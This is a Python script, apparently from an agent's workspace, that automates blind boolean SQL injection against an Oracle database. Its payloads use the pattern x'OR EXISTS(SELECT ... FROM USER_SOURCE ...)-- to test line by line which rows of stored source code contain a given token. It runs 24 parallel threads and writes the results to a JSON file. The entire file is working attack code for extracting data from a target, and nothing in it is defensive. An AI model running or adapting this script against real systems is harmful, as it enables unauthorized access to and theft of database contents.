"""Скан USER_SOURCE по токену: номера строк, где токен встречается.

Проба на строку — один запрос, строки опрашиваются параллельно. Условие
сравнивается по номеру строки, поэтому токен должен быть уникален внутри
строки, а не в объекте: подходит любой короткий фрагмент.

    python3 src_scan.py SELECT 1 2500
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100
DATA = '/vercel/share/v0-project/data/grp'


def payload_len(cond):
    return len(PREFIX + cond + SUFFIX)


def scan(token, first=1, last=2500, workers=24):
    def one(line):
        cond = "EXISTS(SELECT 1 FROM USER_SOURCE WHERE LINE=%d AND INSTR(TEXT,'%s')!=0)" % (line, token)
        if payload_len(cond) > LIMIT:
            return line, None
        try:
            return line, truth(cond, anchored=False)
        except Exception:  # noqa: BLE001
            return line, None

    hits = []
    with ThreadPoolExecutor(max_workers=workers) as pool:
        for line, ok in pool.map(one, range(first, last + 1)):
            if ok:
                hits.append(line)
    return hits


def main():
    token = sys.argv[1]
    first = int(sys.argv[2]) if len(sys.argv) > 2 else 1
    last = int(sys.argv[3]) if len(sys.argv) > 3 else 2500
    hits = scan(token, first, last)
    print('строки с %r: %s' % (token, hits or 'нет'), flush=True)
    with open(os.path.join(DATA, 'src_scan_%s.json' % token.replace('/', '_')), 'w',
              encoding='utf-8') as fh:
        json.dump({'token': token, 'hits': hits}, fh, ensure_ascii=False, indent=1)


if __name__ == '__main__':
    main()
